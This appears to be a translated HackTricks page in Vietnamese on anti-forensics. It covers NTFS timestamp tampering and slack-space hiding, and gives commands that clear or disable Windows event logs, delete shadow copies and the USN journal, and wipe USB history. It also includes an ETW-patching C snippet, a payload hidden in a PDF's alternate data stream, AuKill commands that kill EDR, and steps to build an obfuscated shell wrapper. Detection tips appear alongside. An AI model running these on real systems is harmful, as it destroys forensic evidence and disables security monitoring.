# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Kỹ thuật chống pháp y

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Dấu thời gian

Kẻ tấn công có thể muốn **thay đổi dấu thời gian của tệp** để tránh bị phát hiện.\
Có thể tìm thấy dấu thời gian bên trong MFT trong các thuộc tính `$STANDARD_INFORMATION` \_\_ và \_\_ `$FILE_NAME`.

Cả hai thuộc tính đều có 4 dấu thời gian: **chỉnh sửa**, **truy cập**, **tạo** và **chỉnh sửa bản ghi MFT** (MACE hoặc MACB).

**Windows Explorer** và các công cụ khác hiển thị thông tin từ **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp - Công cụ chống pháp y

Công cụ này **chỉnh sửa** thông tin dấu thời gian bên trong **`$STANDARD_INFORMATION`** **nhưng** **không** chỉnh sửa thông tin bên trong **`$FILE_NAME`**. Do đó, có thể **nhận diện** **hoạt động** **đáng ngờ**.

### Usnjrnl

**Nhật ký USN** (Nhật ký số thứ tự cập nhật) là một tính năng của NTFS (hệ thống tệp Windows NT), giúp theo dõi các thay đổi trên ổ đĩa. Công cụ [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) cho phép kiểm tra những thay đổi này.

![TimeStomp - Công cụ chống pháp y - Usnjrnl: Nhật ký USN (Nhật ký số thứ tự cập nhật) là một tính năng của NTFS (hệ thống tệp Windows NT), giúp theo dõi các thay đổi trên ổ đĩa. ...](<../../images/image (801).png>)

Hình ảnh trước đó là **đầu ra** do **công cụ** hiển thị, qua đó có thể thấy một số **thay đổi đã được thực hiện** đối với tệp.

### $LogFile

**Mọi thay đổi siêu dữ liệu đối với hệ thống tệp đều được ghi nhật ký** trong một quy trình được gọi là [ghi nhật ký trước](https://en.wikipedia.org/wiki/Write-ahead_logging). Siêu dữ liệu được ghi nhật ký được lưu trong một tệp có tên `**$LogFile**`, nằm trong thư mục gốc của hệ thống tệp NTFS. Có thể dùng các công cụ như [LogFileParser](https://github.com/jschicht/LogFileParser) để phân tích cú pháp tệp này và nhận diện các thay đổi.

![Usnjrnl - $LogFile: Mọi thay đổi siêu dữ liệu đối với hệ thống tệp đều được ghi nhật ký trong một quy trình được gọi là ghi nhật ký trước. Siêu dữ liệu được ghi nhật ký được lưu trong một tệp có tên $LogFile, nằm trong thư mục gốc...](<../../images/image (137).png>)

Một lần nữa, trong đầu ra của công cụ, có thể thấy rằng **một số thay đổi đã được thực hiện**.

Cũng có thể dùng cùng công cụ để xác định **dấu thời gian đã được chỉnh sửa vào thời điểm nào**:

![Usnjrnl - $LogFile: Cũng có thể dùng cùng công cụ để xác định dấu thời gian đã được chỉnh sửa vào thời điểm nào](<../../images/image (1089).png>)

- CTIME: Thời điểm tạo tệp
- ATIME: Thời điểm chỉnh sửa tệp
- MTIME: Thời gian sửa đổi mục đăng ký MFT của tệp
- RTIME: Thời gian truy cập tệp

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>So sánh `$STANDARD_INFORMATION` và `$FILE_NAME`

Một cách khác để xác định các tệp bị sửa đổi đáng ngờ là so sánh thời gian trên cả hai thuộc tính để tìm **điểm không khớp**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nano giây

Dấu thời gian **NTFS** có **độ chính xác** là **100 nano giây**. Vì vậy, việc phát hiện các tệp có dấu thời gian như 2010-10-10 10:10:**00.000:0000 là rất đáng ngờ**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - Công cụ chống pháp chứng

Công cụ này có thể sửa đổi cả hai thuộc tính `$STARNDAR_INFORMATION` và `$FILE_NAME`. Tuy nhiên, từ Windows Vista trở đi, cần có hệ điều hành đang chạy để sửa đổi thông tin này.

## <span class="translation-source-anchor" id="data-hiding"></span>Ẩn dữ liệu

NFTS sử dụng cụm và kích thước thông tin tối thiểu. Điều đó có nghĩa là nếu một tệp chiếm một cụm rưỡi thì **nửa còn lại sẽ không được sử dụng** cho đến khi tệp bị xóa. Khi đó, có thể **ẩn dữ liệu trong vùng trống này**.

Có những công cụ như slacker cho phép ẩn dữ liệu trong vùng "ẩn" này. Tuy nhiên, việc phân tích `$logfile` và `$usnjrnl` có thể cho thấy dữ liệu đã được thêm vào:

![SetMace - Công cụ chống pháp chứng - Ẩn dữ liệu: Có những công cụ như slacker cho phép ẩn dữ liệu trong vùng "ẩn" này. Tuy nhiên, việc phân tích $logfile và $usnjrnl có thể cho thấy...](<../../images/image (1060).png>)

Sau đó, có thể trích xuất vùng trống này bằng các công cụ như FTK Imager. Lưu ý rằng loại công cụ này có thể lưu nội dung ở dạng bị làm rối hoặc thậm chí được mã hóa.

## UsbKill

Đây là công cụ sẽ **tắt máy tính nếu phát hiện bất kỳ thay đổi nào ở các cổng USB** .\
Một cách để phát hiện công cụ này là kiểm tra các tiến trình đang chạy và **xem xét từng tập lệnh Python đang chạy**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Các bản phân phối Linux chạy trực tiếp

Các bản phân phối này được **chạy trong bộ nhớ** RAM. Cách duy nhất để phát hiện chúng là **khi hệ thống tệp NTFS được gắn với quyền ghi**. Nếu chỉ được gắn với quyền đọc thì sẽ không thể phát hiện sự xâm nhập.

## <span class="translation-source-anchor" id="secure-deletion"></span>Xóa an toàn

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Tự xóa bị trì hoãn trong Windows

Một ảnh Windows đang chạy có thể bị khóa khi tiến trình của nó còn hoạt động. Một tiến trình có thể giao việc xóa cho tiến trình con `cmd.exe`, dùng `choice` làm bộ hẹn giờ, rồi thoát trước khi shell chạy đến `del`. Khoảng trễ cho phép tiến trình ban đầu giải phóng handle ảnh của nó; cần đặt đường dẫn đầy đủ trong dấu ngoặc kép nếu đường dẫn có chứa khoảng trắng.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Khi chuỗi này được cung cấp trực tiếp làm đối số cho `cmd.exe` thay vì được nhập từ một dấu nhắc `cmd` tương tác khác, hãy dùng `&` thay cho `^&` và `>nul` thay cho `^>nul`. Thao tác này xóa mục thư mục; đây **không phải là xóa an toàn** và không loại bỏ các dấu vết pháp chứng khác như dấu vết thực thi, tác vụ, nhật ký hệ thống tệp. Tìm các tiến trình con `cmd.exe` tồn tại trong thời gian ngắn, có dòng lệnh kết hợp `choice /T`, `Del` và đường dẫn ảnh tiến trình của tiến trình cha.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Cấu hình Windows

Có thể vô hiệu hóa một số phương thức ghi nhật ký của Windows để khiến việc điều tra pháp chứng khó khăn hơn nhiều.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Vô hiệu hóa dấu thời gian - UserAssist

Đây là khóa Registry lưu ngày và giờ mỗi tệp thực thi được người dùng chạy.

Vô hiệu hóa UserAssist cần hai bước:

1. Đặt hai khóa Registry `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` và `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled` về 0 để báo rằng chúng ta muốn tắt UserAssist.
2. Xóa các cây con trong Registry có dạng `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Vô hiệu hóa dấu thời gian - Prefetch

Tính năng này lưu thông tin về các ứng dụng đã chạy nhằm cải thiện hiệu suất của hệ thống Windows. Tuy nhiên, thông tin này cũng có thể hữu ích cho công tác pháp chứng.

- Chạy `regedit`
- Chọn đường dẫn tệp `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Nhấp chuột phải vào cả `EnablePrefetcher` và `EnableSuperfetch`
- Chọn Sửa đổi cho từng mục để đổi giá trị từ 1 (hoặc 3) thành 0
- Khởi động lại

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Vô hiệu hóa dấu thời gian - Thời gian truy cập lần cuối

Mỗi khi mở một thư mục trên ổ đĩa NTFS của máy chủ Windows NT, hệ thống sẽ **cập nhật trường dấu thời gian trên từng thư mục được liệt kê**, gọi là thời gian truy cập lần cuối. Trên ổ đĩa NTFS được sử dụng nhiều, việc này có thể ảnh hưởng đến hiệu suất.

1. Mở Registry Editor (Regedit.exe).
2. Duyệt đến `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Tìm `NtfsDisableLastAccessUpdate`. Nếu khóa này không tồn tại, hãy thêm DWORD này và đặt giá trị thành 1 để vô hiệu hóa quy trình.
4. Đóng Registry Editor rồi khởi động lại máy chủ.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Xóa lịch sử USB

Tất cả **mục thiết bị USB** được lưu trong Windows Registry, dưới khóa Registry **USBSTOR** , chứa các khóa con được tạo mỗi khi bạn cắm thiết bị USB vào PC hoặc máy tính xách tay. Bạn có thể tìm khóa này tại H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Xóa khóa này** sẽ xóa lịch sử USB.\
Bạn cũng có thể dùng công cụ [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) để đảm bảo đã xóa chúng (và để xóa chúng).

Một tệp khác lưu thông tin về các USB là tệp `setupapi.dev.log` trong `C:\Windows\INF`. Tệp này cũng nên được xóa.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Tắt Bản sao Ảnh chụp

**Liệt kê** các bản sao ảnh chụp bằng `vssadmin list shadowstorage`\
**Xóa** chúng bằng cách chạy `vssadmin delete shadow`

Bạn cũng có thể xóa chúng qua giao diện đồ họa bằng cách làm theo các bước được đề xuất tại [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Để tắt các bản sao ảnh chụp, hãy làm theo [các bước tại đây](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Mở chương trình Services bằng cách nhập "services" vào hộp tìm kiếm văn bản sau khi nhấp vào nút Bắt đầu của Windows.
2. Trong danh sách, tìm "Volume Shadow Copy", chọn mục đó, rồi mở Properties bằng cách nhấp chuột phải.
3. Chọn Disabled từ menu thả xuống "Startup type", rồi xác nhận thay đổi bằng cách nhấp vào Apply và OK.

Bạn cũng có thể sửa đổi cấu hình để chọn những tệp nào sẽ được sao chép vào bản sao ảnh chụp trong registry `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Ghi đè các tệp đã xóa

- Bạn có thể dùng một **công cụ của Windows**: `cipher /w:C` Lệnh này sẽ yêu cầu cipher xóa mọi dữ liệu khỏi dung lượng đĩa chưa sử dụng hiện có trên ổ C.
- Bạn cũng có thể dùng các công cụ như [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Xóa nhật ký sự kiện Windows

- Windows + R --> eventvwr.msc --> Mở rộng "Windows Logs" --> Nhấp chuột phải vào từng danh mục và chọn "Clear Log"
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Tắt nhật ký sự kiện Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Trong mục dịch vụ, hãy tắt dịch vụ "Windows Event Log"
- `WEvtUtil.exec clear-log` hoặc `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Tắt $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Can thiệp vào ghi nhật ký nâng cao và dấu vết (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Ghi nhật ký ScriptBlock/Module của PowerShell

Các phiên bản Windows 10/11 và Windows Server gần đây lưu giữ **nhiều dấu vết pháp chứng PowerShell phong phú** trong
`Microsoft-Windows-PowerShell/Operational` (sự kiện 4104/4105/4106).  
Kẻ tấn công có thể tắt hoặc xóa chúng ngay lập tức:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Người phòng thủ nên theo dõi các thay đổi đối với những khóa registry đó và việc xóa hàng loạt sự kiện PowerShell.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Vá ETW (Event Tracing for Windows)

Các sản phẩm bảo mật điểm cuối phụ thuộc nhiều vào ETW. Một phương pháp né tránh phổ biến năm 2024 là
vá `ntdll!EtwEventWrite`/`EtwEventWriteFull` trong bộ nhớ để mọi lệnh gọi ETW đều trả về `STATUS_SUCCESS`
mà không phát ra sự kiện:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Các PoC công khai (ví dụ: `EtwTiSwallow`) triển khai cùng một kỹ thuật nguyên thủy bằng PowerShell hoặc C++.  
Vì bản vá chỉ áp dụng trong **phạm vi tiến trình**, các EDR chạy bên trong những tiến trình khác có thể không phát hiện được.<sup>[[5]](#references)</sup>
Phát hiện: so sánh `ntdll` trong bộ nhớ với bản trên đĩa, hoặc thiết lập hook trước khi vào chế độ người dùng.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Sự hồi sinh của luồng dữ liệu thay thế (ADS)

Trong các chiến dịch mã độc năm 2023 (ví dụ: trình tải của **FIN12** ), người ta phát hiện các tệp nhị phân giai đoạn hai được cất giấu
trong ADS để tránh các trình quét truyền thống:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Liệt kê các luồng bằng `dir /R`, `Get-Item -Stream *` hoặc `streams64.exe` của Sysinternals.
Sao chép tệp chủ sang FAT/exFAT hoặc qua SMB sẽ loại bỏ luồng ẩn; điều này có thể được
các nhà điều tra sử dụng để khôi phục tải trọng.

### BYOVD & “AuKill” (2023)

Bring-Your-Own-Vulnerable-Driver hiện thường xuyên được dùng để **chống điều tra số** trong các vụ xâm nhập bằng mã độc tống tiền
.  
Công cụ mã nguồn mở **AuKill** tải một trình điều khiển đã được ký nhưng dễ bị khai thác (`procexp152.sys`) để
đình chỉ hoặc chấm dứt hoạt động của EDR và các cảm biến điều tra số **trước khi mã hóa và phá hủy nhật ký**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Sau đó, trình điều khiển bị gỡ bỏ, để lại rất ít dấu vết.<sup>[[1]](#references)</sup>  
Biện pháp giảm thiểu: bật danh sách chặn trình điều khiển dễ bị khai thác của Microsoft (HVCI/SAC),
và cảnh báo khi dịch vụ kernel được tạo từ các đường dẫn mà người dùng có thể ghi.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Chống điều tra số trên Linux: tự vá và C2 trên đám mây (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Tự vá các dịch vụ bị xâm nhập để giảm khả năng bị phát hiện (Linux)
Kẻ tấn công ngày càng thường “tự vá” dịch vụ ngay sau khi khai thác dịch vụ đó, vừa để ngăn bị khai thác lại, vừa để vô hiệu hóa các cơ chế phát hiện dựa trên lỗ hổng. Ý tưởng là thay thế các thành phần dễ bị tấn công bằng các tệp nhị phân/JAR chính thức mới nhất từ dự án nguồn, để các trình quét báo rằng máy chủ đã được vá trong khi cơ chế duy trì quyền truy cập và C2 vẫn hoạt động.<sup>[[3]](#references)</sup>

Ví dụ: lỗ hổng RCE Apache ActiveMQ OpenWire (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Sau khi khai thác, kẻ tấn công tải các tệp JAR chính thức từ Maven Central (repo1.maven.org), xóa các tệp JAR dễ bị tấn công trong bản cài đặt ActiveMQ rồi khởi động lại môi giới.
- Việc này khắc phục lỗ hổng RCE ban đầu nhưng vẫn duy trì các điểm bám khác (cron, thay đổi cấu hình SSH, các implant C2 riêng biệt).

Ví dụ vận hành (minh họa)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Mẹo điều tra số/săn tìm mối đe dọa
- Rà soát các thư mục dịch vụ để tìm những tệp nhị phân/JAR bị thay thế ngoài lịch trình:
  - Debian/Ubuntu: `dpkg -V activemq` và so sánh hàm băm/đường dẫn tệp với các máy nhân bản kho lưu trữ.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Tìm các phiên bản JAR có trên đĩa nhưng không thuộc quyền quản lý của trình quản lý gói, hoặc các liên kết tượng trưng được cập nhật ngoài quy trình.
- Dòng thời gian: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` để đối chiếu ctime/mtime với khoảng thời gian bị xâm nhập.
- Lịch sử shell/dữ liệu đo từ xa tiến trình: tìm bằng chứng về việc dùng `curl`/`wget` để truy cập `repo1.maven.org` hoặc các CDN phân phối hiện vật khác ngay sau khi khai thác ban đầu.
- Quản lý thay đổi: xác minh ai đã áp dụng “bản vá” và vì sao, chứ không chỉ xác nhận rằng đã có phiên bản được vá.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 qua dịch vụ đám mây bằng bearer token và trình tải giai đoạn đầu chống phân tích
Kỹ thuật được quan sát kết hợp nhiều đường dẫn C2 đường dài và đóng gói chống phân tích:<sup>[[3]](#references)</sup>
- Trình tải ELF PyInstaller được bảo vệ bằng mật khẩu nhằm cản trở việc chạy trong sandbox và phân tích tĩnh (ví dụ: PYZ được mã hóa, giải nén tạm thời vào `/_MEI*`).
  - Dấu hiệu: các kết quả khớp của `strings` như `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Hiện vật lúc chạy: giải nén vào `/tmp/_MEI*` hoặc các đường dẫn `--runtime-tmpdir` tùy chỉnh.
- C2 dựa trên Dropbox, sử dụng OAuth Bearer token được mã hóa cứng
  - Dấu hiệu mạng: `api.dropboxapi.com` / `content.dropboxapi.com` cùng với `Authorization: Bearer <token>`.
  - Săn tìm trong proxy/NetFlow/Zeek/Suricata các kết nối HTTPS đi ra tới miền Dropbox từ những máy chủ thường không đồng bộ tệp.
- C2 song song/dự phòng qua đường hầm (ví dụ: Cloudflare Tunnel `cloudflared`), duy trì quyền kiểm soát nếu một kênh bị chặn.
  - IOC trên máy chủ: tiến trình/đơn vị `cloudflared`, cấu hình tại `~/.cloudflared/*.json`, kết nối đi ra cổng 443 tới các điểm biên Cloudflare.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Duy trì bám trụ và “hoàn tác biện pháp củng cố bảo mật” để giữ quyền truy cập (ví dụ trên Linux)
Kẻ tấn công thường kết hợp tự vá với các phương thức duy trì quyền truy cập lâu dài:<sup>[[3]](#references)</sup>
- Cron/Anacron: chỉnh sửa phần sơ khai `0anacron` trong từng thư mục `/etc/cron.*/` để thực thi định kỳ.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Hoàn tác việc củng cố bảo mật cấu hình SSH: bật đăng nhập root và thay đổi shell mặc định của các tài khoản ít quyền.
  - Săn tìm việc bật đăng nhập root:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Săn tìm các shell tương tác đáng ngờ trên tài khoản hệ thống (ví dụ: `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Các hiện vật beacon ngẫu nhiên, tên ngắn (8 ký tự chữ cái) được ghi xuống đĩa và cũng kết nối tới C2 trên đám mây:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Người phòng thủ nên đối chiếu các hiện vật này với mức độ lộ ra bên ngoài và các sự kiện vá dịch vụ để phát hiện việc tự khắc phục chống giám định, được dùng để che giấu hành vi khai thác ban đầu.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Thực thi shell nhúng tĩnh

Một trình bao bọc tập lệnh có trình thông dịch nhúng và các phần triển khai lệnh có thể chạy những thao tác shell được hỗ trợ bên trong một tệp thực thi duy nhất, thay vì khởi chạy `/bin/sh` và các tiến trình tiện ích riêng biệt. HimitsuShell tạo ra một tệp nhị phân musl tĩnh như vậy. Không giống [các trình bao bọc SHc](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), các lệnh tích hợp sẵn của nó không cần khởi chạy shell của máy chủ hoặc một tiến trình tiện ích riêng. Các lệnh không được hỗ trợ có thể chuyển sang shell hệ thống.<sup>[[9]](#references)</sup>

Điều này làm giảm khả năng quan sát tiến trình shell và các tiến trình con gọi `execve`.<sup>[[9]](#references)</sup> Tiến trình trình bao bọc và các lệnh gọi hệ thống của nó vẫn có thể được quan sát thông qua các điểm truy vết kernel, vì vậy không nên hiểu theo nghĩa đen tuyên bố của dự án rằng nó vô hình ngay cả với hoạt động truy vết kernel.<sup>[[9]](#references)[[11]](#references)</sup>

Đối với bản dựng x86_64 được tài liệu hóa, hãy giữ tên đầu vào là `launcher.sh` và sao chép nó vào container trước khi biên dịch. Tệp đầu ra là `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

`compile.sh` công khai mã hóa tập lệnh bằng AES-256-CTR, mã hóa giá trị hết hạn và các khóa/IV trung gian bằng AES-256-CBC, chuyển các tệp đã mã hóa thành mảng C bằng `xxd -i`, rồi liên kết chúng với `lib.bc` bằng `-static -s`. Khóa mã hóa cuối cùng và IV cũng được nhúng vào, vì vậy đây là biện pháp chống trích xuất tĩnh thông thường, chứ không phải bí mật không bao giờ có thể khôi phục.<sup>[[10]](#references)</sup>

Các lượt LLVM mặc định là `-sobf` và `-sub`. Hãy chỉnh sửa `/var/work/compile.sh` trước khi dựng để bật các lựa chọn thay thế được tài liệu hóa, chẳng hạn như làm phẳng luồng điều khiển (`fla`) hoặc luồng điều khiển giả (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Hãy kiểm tra khả năng tương thích của tập lệnh trước khi dựa vào trình bao bọc này: dự án hướng đến cú pháp shell POSIX, cảnh báo rằng tập lệnh Bash/Zsh có thể không chạy được và cho biết các lệnh nằm ngoài tập lệnh tích hợp sẽ gọi shell hệ thống.<sup>[[9]](#references)</sup>

Để phân tích luồng điều khiển đã được làm phẳng, hãy xem [bỏ qua luồng điều khiển phẳng bằng lát cắt thực thi hẹp](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Sophos X-Ops – AuKill: Trình điều khiển dễ bị tấn công được vũ khí hóa để vô hiệu hóa EDR (tháng 3 năm 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Vá EtwEventWrite để ẩn mình: Phát hiện và săn tìm (tháng 6 năm 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Vá lỗi để duy trì hiện diện: Phần mềm độc hại DripDropper trên Linux di chuyển qua đám mây như thế nào](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Thực thi mã từ xa qua OpenWire của Apache ActiveMQ (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Ẩn .NET của bạn - ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Phát hiện một biến thể SectopRAT được nhúng trong phần mềm hợp pháp](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – lệnh choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – lệnh del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [Tệp README của HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Tập lệnh dựng HimitsuShell](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Biểu đồ tần suất sự kiện nhân Linux và theo dõi syscall](https://docs.kernel.org/trace/histogram.html)
